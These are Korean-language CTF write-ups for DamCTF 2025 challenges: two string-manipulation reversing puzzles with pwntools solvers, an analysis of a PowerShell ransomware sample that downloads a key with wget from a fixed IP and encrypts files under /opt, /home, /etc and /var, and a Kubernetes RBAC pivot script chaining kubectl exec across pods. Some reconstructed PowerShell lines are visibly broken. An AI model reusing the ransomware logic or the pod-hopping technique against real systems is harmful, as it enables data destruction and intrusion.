https://gitlab.com/osusec/damctf-2025-challenges

# rev/Is it data or data

### Challenge

번호를 입력할 때마다 내부 문자열에 대응하는 연산이 적용된다. 목표 문자열인 `inagalaxyfarfaraway`를 완성하면 플래그를 얻을 수 있다.

분석한 각 입력의 동작은 다음과 같다.

```text
4  : 'f' 추가
5  : 마지막 문자 -1
6  : 마지막 문자 +3
7  : 'a' 추가
9  : 'z' 추가
10 : 'm' 추가
11 : 마지막 문자를 't'로 변경
13 : 마지막 문자 삭제
15 : 'r' 추가
```

이외에도 입력 횟수가 7회가 되는 순간 `g`가 자동으로 추가된다.

직접 추가할 수 있는 문자는 제한적이지만, 마지막 문자에 `+3`과 `-1`을 반복 적용할 수 있으므로 원하는 문자로 변환할 수 있다. 여기서 변수는 자동으로 추가되는 `g`의 위치다. 목표 문자열에서 `g`는 네 번째 문자이므로, 7번째 입력 직전에 문자열을 `ina`로 만들어야 한다.

### Solve

첫 7번의 입력으로 `ina`를 만들면 자동으로 `g`가 붙는다.

```text
4  -> f
6  -> i
10 -> im
6  -> ip
5  -> io
5  -> in
7  -> ina
```

7번째 입력 직후 자동 동작이 실행되어 문자열은 `inag`가 된다.

이후 각 목표 문자는 `f`를 추가한 뒤 `+3`과 `-1`을 조합해 생성했다. 목표 문자를 $char$라 하면 필요한 연산 수는 다음 조건을 만족한다.

$$
\mathrm{ord}(char)=\mathrm{ord}(f)+3i-d  
$$

여기서 $i$는 `6`의 횟수, $d$는 `5`의 횟수다.

```python
from pwn import *

p = process("./chal")


def send(command):
    p.sendlineafter(b">", str(command).encode())


# 7번째 입력 직후 자동으로 g가 붙도록 ina를 만든다.
for command in [4, 6, 10, 6, 5, 5, 7]:
    send(command)

for char in "alaxyfarfaraway":
    send(4)  # f 추가

    current = ord("f")
    target = ord(char)

    while current < target:
        send(6)       # 마지막 문자 +3
        current += 3

    while current > target:
        send(5)       # 마지막 문자 -1
        current -= 1

p.interactive()
```

---

# rev/Its data not data

### Challenge

같은 문자열 조작 방식을 확장한 후속 문제다. 첫 입력은 초기 상태를 결정하는 시드로 사용되며, 100번 이내의 명령으로 `episode3,57min34sec`를 완성해야 한다.

매 턴 현재 문자열과 목표 문자열이 출력된다.

```text
Move Number: ...
Target : ...
Current: ...
>
```

대부분의 숫자 명령은 현재 작업 위치의 문자를 변경한다.

```text
1  : 문자를 지정한 ASCII 값으로 설정
2  : 문자 +3
3  : 문자 -1
7  : '7'로 설정
8  : 인접 위치 교환
9  : 인접 위치 교환
15 : 'G'로 설정
19 : 'c'로 설정
22 : ';'로 설정
24 : 'q'로 설정
57 : 'W'로 설정
```

숫자 명령만으로는 일부 위치만 수정할 수 있지만, 숫자로 변환되지 않는 입력도 별도로 처리된다.

```cpp
try {
    stoi(input);
}
catch (const std::invalid_argument &) {
    if (input == "l")
        return move_left();
    if (input == "r")
        return move_right();
}
```

`l`과 `r`은 작업 위치를 좌우로 이동하고, 문자열 끝에서는 반대편으로 순환한다. 따라서 원하는 위치를 작업 지점으로 옮긴 뒤 숫자 명령을 적용하면 문자열 전체를 수정할 수 있다.

또한 `2`와 `3`의 연속 사용 횟수에 따라 증감량이 랜덤해지지만, 다른 명령을 실행하면 카운터가 초기화된다. 각 문자를 직접 설정하는 명령으로 시작하면 이후의 `2`와 `3`을 고정된 `+3`, `-1` 연산으로 사용할 수 있다.

### Solve

각 위치를 기준 문자로 설정한 뒤 증감 명령을 조합했다.

```text
19, 2, 3       -> c +3 -1     = e
24, 3          -> q -1        = p
19, 2, 2       -> c +3 +3     = i
24, 2, 3       -> q +3 -1     = s
24, 3, 3       -> q -1 -1     = o
19, 2, 3, 3    -> c +3 -1 -1  = d
```

이미 목표 문자와 일치하는 위치는 수정하지 않고 `r`로 넘어간다. 최종 솔버는 초기 시드에 맞춰 위치별 명령을 순서대로 보낸다. 

```python
from pwn import *

HOST = "itsdatanotdata.chals.damctf.xyz"
PORT = 39531


def send_command(io, command):
    io.sendlineafter(b">", str(command).encode())


while True:
    try:
        p = remote(HOST, PORT)
        p.sendline(b"10")

        for _ in range(9):
            send_command(p, "l")

        transforms = [
            ("19", ["2", "3"]),           # e
            ("24", ["3"]),                # p
            ("19", ["2", "2"]),           # i
            ("24", ["2", "3"]),           # s
            ("24", ["3", "3"]),           # o
            ("19", ["2", "3", "3"]),      # d
            ("19", ["2", "3"]),           # e
            (None, []),                    # 3
            (None, []),                    # ,
            (None, []),                    # 5
            ("7", ["2", "3", "3"]),        # 7
            ("7", ["3", "3", "3", "3"]),   # m
            ("19", ["2", "2"]),           # i
            ("24", ["3", "3", "3"]),      # n
            ("7", ["8", "2"]),            # 3
            ("7", ["3", "3", "3", "3", "9", "9", "3"]),  # 4
        ]

        for base, operations in transforms:
            if base is not None:
                send_command(p, base)

            for command in operations:
                send_command(p, command)

            send_command(p, "r")

        tail = [
            "24", "2", "3", "r",
            "19", "2", "3", "r",
            "19", "r",
            *["r"] * 7,
            *["3"] * 4,
            "r",
            "9", "9", "3", "3", "3", "3",
            "9", "9", "3", "3", "3", "3",
            "9", "9", "3", "3", "3", "3",
            "9", "9", "3", "3", "3",
            "9", "9",
            "r",
            "l", "l",
            "7", "3", "3", "8",
            "7", "3", "3", "8", "8", "3", "3",
        ]

        for command in tail:
            send_command(p, command)

        p.interactive()
        break

    except EOFError:
        p.close()
```

---

# rev/bashps1

### Challenge

> WARNING: do not run this! this will actually mess up your system!

난독화된 PowerShell 스크립트 `bash.ps1` 과 암호화된 파일 `enc` 가 주어진다. 스크립트는 리눅스에서 돌아가는 랜섬웨어이다. 

난독화 방식은 명령 이름을 `Get-Command` 의 와일드카드로 가리는 것이다.

```powershell
I?????-E?????????   ->  Invoke-Expression
R?m???-I???         ->  Remove-Item
/???/id             ->  /usr/bin/id
/???/?at            ->  /usr/bin/cat
/???/?ge?           ->  /usr/bin/wget
```

복원한 스크립트는 다음과 같다. 실행 환경을 세 단계로 검사한다.

bash.ps1:

```powershell
function function_B
{
    if (int -u) -cne -not [bool][byte]){exit}
    if (-not ((&(Get-Command /???/?at) /etc/*release*) | grep noble)){exit}
    if ((&(Get-Command /???/?at) /sys/class/net/enp0s3/address) -cne "08:00:27:eb:6b:49"){exit}
}
```

`id -u` 로 root인지 보고, `/etc/*release*` 에 `noble` 이 있는지로 Ubuntu 24.04인지 보고, 마지막으로 특정 MAC 주소인지 본다. 세 번째 검사는 실수로 실행되는 것을 막기 위해 출제자가 넣은 걸로 보인다.

그 다음 `/etc/*release*` 의 내용을 이어 붙여 문자 테이블을 만든다. 와일드카드로 가린 명령을 실제로 완성하는 데 쓰이는 부분이다.

```powershell
function function_C
{
    $arr = (&(Get-Command /???/?at) /etc/*release*).split('\n')
    $res = ($arr[0] += $arr[1].split('=')[0] += ... ).Tochararray()0..9
    $res = (-join ($res | sort-object | get-unique))
    $Global:g_arr = $res
}
```

가장 중요한 파트는 키를 받아 오는 부분이다.

```powershell
function function_D
{
    $url = "35.87.165.65:31337/key"
    $A = "A"
    &(Get-Command /???/wget) $url -q -O $A
}
```

받은 키로 `/opt`, `/home`, `/etc`, `/var` 아래 파일을 전부 AES-256-CBC로 덮어쓰고, 마지막에 키 파일을 지운다.

```powershell
function functino_E
{
    foreach ($unknown in (&(Get-Command I?????-E?????????) ('find /opt/ -type f')))
    {
        &(Get-Command I?????-E?????????) ("openssl enc -aes-256-cbc -pass file: key -in $unknown -out $unknown ")
    }
    ...
}

function function_F
{
    &(Get-Command R?m???-I???) A
}
```

함께 주어진 `enc` 가 바로 이 방식으로 암호화된 파일이므로, 같은 키를 받아 오면 복호화할 수 있다.

### Solve

키 서버가 살아 있어서 그대로 받으면 된다.

```
wget -O key http://35.87.165.65:31337/key
openssl enc -d -aes-256-cbc -in enc -out dec -pass file:./key
cat dec
```

키 값을 화면에서 복사해 PowerShell에 그대로 붙여 넣으면 개행과 인코딩 때문에 복호화가 실패한다. `wget` 으로 파일에 저장해 `-pass file:./key` 로 넘겨야 한다.

---

# sysadmin/splelunk8ing

### Challenge

쿠버네티스 RBAC 권한을 따라 여러 파드를 이동해 플래그에 도달하는 문제다. `player.kubeconfig` 하나가 주어진다. 

플래그는 `mike/november` 파드에 Secret 볼륨으로 마운트되어 있다.

```bash
kubectl --kubeconfig player.kubeconfig \
  get pod november -n mike -o json |
  jq '.spec.volumes'
```

`player` 계정은 모든 파드와 RBAC 정보를 조회할 수 있지만, 임의의 파드에서 명령을 실행할 수는 없다. `kubectl exec`에는 `pods`가 아니라 `pods/exec` 서브리소스의 `create` 권한이 필요하기 때문이다.

```bash
kubectl --kubeconfig player.kubeconfig \
  get rolebindings,clusterrolebindings -A -o wide |
  grep player
```

RoleBinding을 확인해 보면 실제로 `player`에게 직접 주어진 실행 권한은 `uniform/lima` 파드뿐이다.
```
uniform   lima-access        Role/lima-access
          read-rbac-pods-global   ClusterRole/rbac-pods-read
```

첫 번째 Role은 `uniform/lima` 파드에서만 `pods/exec`를 허용한다.

```yaml
rules:
- apiGroups: [""]
  resources: ["pods/exec"]
  resourceNames: ["lima"]
  verbs: ["get", "create"]
```

두 번째 ClusterRole은 클러스터 전체의 ServiceAccount와 RBAC 정보를 읽을 수 있게 해 준다.

즉, 클러스터 전체의 ServiceAccount, Role, RoleBinding을 조회할 수 있다는 의미이다. 

각 파드의 ServiceAccount에는 또 다른 파드에 대한 `exec` 권한이 연결되어 있으므로, 이를 따라가면 최종적으로 목표인 `mike/november`까지 도달할 수 있다.

Role 이름은 다음 형식이라 대상 파드를 쉽게 추출할 수 있다.

```text
<pod>-access
<pod>-access-from-<source>
```

즉 RoleBinding의 주체 ServiceAccount에서, 해당 Role이 허용하는 파드의 ServiceAccount로 권한 관계 그래프를 복원할 수 있다. 

단, 일부 파드에서는 `kubectl`이 PATH에 없어 `/opt/bitnami/kubectl/bin/kubectl`을 직접 사용해야 한다.

### Solve

우선 RoleBinding 전체를 수집한 뒤 ServiceAccount 간의 권한 관계를 그래프로 만들고, `kube-users/player`에서 `mike/november-sa`까지의 경로를 계산했다.

```
kubectl get rolebindings -A -o wide \
  --kubeconfig player.kubeconfig > bindings.txt
```

이때 bindings.txt 로부터 BFS 알고리즘으로 최단 경로를 구한다. 

```java
function findPath(graph, start, end) {
    const queue = [[start]];         // 큐 사용 (BFS의 특징)
    const visited = new Set([start]);
    
    while (queue.length > 0) {
        const path = queue.shift();  // 큐에서 첫 번째 요소를 꺼냄 (FIFO - BFS 특징)
        const current = path[path.length - 1];
        
        if (current === end) {
            return path;
        }
        
        const neighbors = graph.get(current) || new Set();
        for (const neighbor of neighbors) {
            if (!visited.has(neighbor)) {
                visited.add(neighbor);
                const newPath = [...path, neighbor];
                queue.push(newPath);  // 새 경로를 큐의 끝에 추가 (BFS 특징)
            }
        }
    }
    
    return null;
}
```

이후 찾은 경로대로 `kubectl exec`를 중첩한 셸 스크립트를 생성한다. 

```python
#!/usr/bin/env python3

import re
from collections import defaultdict, deque
from pathlib import Path

BINDINGS_FILE = Path("bindings.txt")
OUTPUT_FILE = Path("solve.sh")

START = "kube-users/player"
TARGET = "mike/november-sa"


def parse_bindings():
    lines = [
        line.split()
        for line in BINDINGS_FILE.read_text().splitlines()[1:]
        if line.strip()
    ]

    for columns in lines:
        if len(columns) < 5:
            continue

        namespace, role_ref, subjects = columns[0], columns[2], columns[4]

        yield namespace, role_ref, subjects.split(",")


def target_service_account(namespace, role_ref):
    role_name = role_ref.split("/", 1)[-1]
    match = re.fullmatch(r"(.+?)-access(?:-from-.+)?", role_name)

    if not match:
        return None

    return f"{namespace}/{match.group(1)}-sa"


def build_graph():
    graph = defaultdict(set)

    for namespace, role_ref, subjects in parse_bindings():
        target = target_service_account(namespace, role_ref)

        if target is None:
            continue

        for subject in subjects:
            if subject != "<none>":
                graph[subject].add(target)

    return graph


def find_path(graph):
    queue = deque([START])
    parent = {START: None}

    while queue:
        current = queue.popleft()

        if current == TARGET:
            break

        for next_node in graph[current]:
            if next_node not in parent:
                parent[next_node] = current
                queue.append(next_node)
    else:
        raise RuntimeError("path not found")

    path = []
    current = TARGET

    while current is not None:
        path.append(current)
        current = parent[current]

    return path[::-1]


def to_pod(service_account):
    namespace, name = service_account.split("/", 1)
    return namespace, name.removesuffix("-sa")


def generate_shell_script(path):
    pods = [to_pod(node) for node in path[1:]]
    lines = ["#!/bin/sh", "set -e", ""]

    for index, (namespace, pod) in enumerate(pods, 1):
        kubectl = (
            "kubectl --kubeconfig player.kubeconfig"
            if index == 1
            else "/opt/bitnami/kubectl/bin/kubectl"
        )

        lines.append(
            f"{kubectl} exec -i -n {namespace} {pod} "
            f"-- /bin/sh <<'EOF{index}'"
        )

    lines.append("cat /flag")

    for index in range(len(pods), 0, -1):
        lines.append(f"EOF{index}")

    return "\n".join(lines) + "\n"


def main():
    path = find_path(build_graph())
    OUTPUT_FILE.write_text(generate_shell_script(path))
    OUTPUT_FILE.chmod(0o755)
```


참고로 찾은 경로는 다음과 같다.

```text
kube-users/player
-> uniform/lima-sa
-> golf/sierra-sa
-> papa/yankee-sa
-> kilo/sierra-sa
-> echo/mike-sa
-> lima/victor-sa
-> papa/hotel-sa
-> india/romeo-sa
-> alpha/tango-sa
-> lima/bravo-sa
-> foxtrot/foxtrot-sa
-> foxtrot/oscar-sa
-> uniform/juliet-sa
-> kilo/alpha-sa
-> mike/november-sa
```


생성된 스크립트를 실행하면 각 파드의 ServiceAccount 권한을 이용해 다음 파드로 이동하고, 마지막 `mike/november` 파드에서 `/flag`를 읽는다.
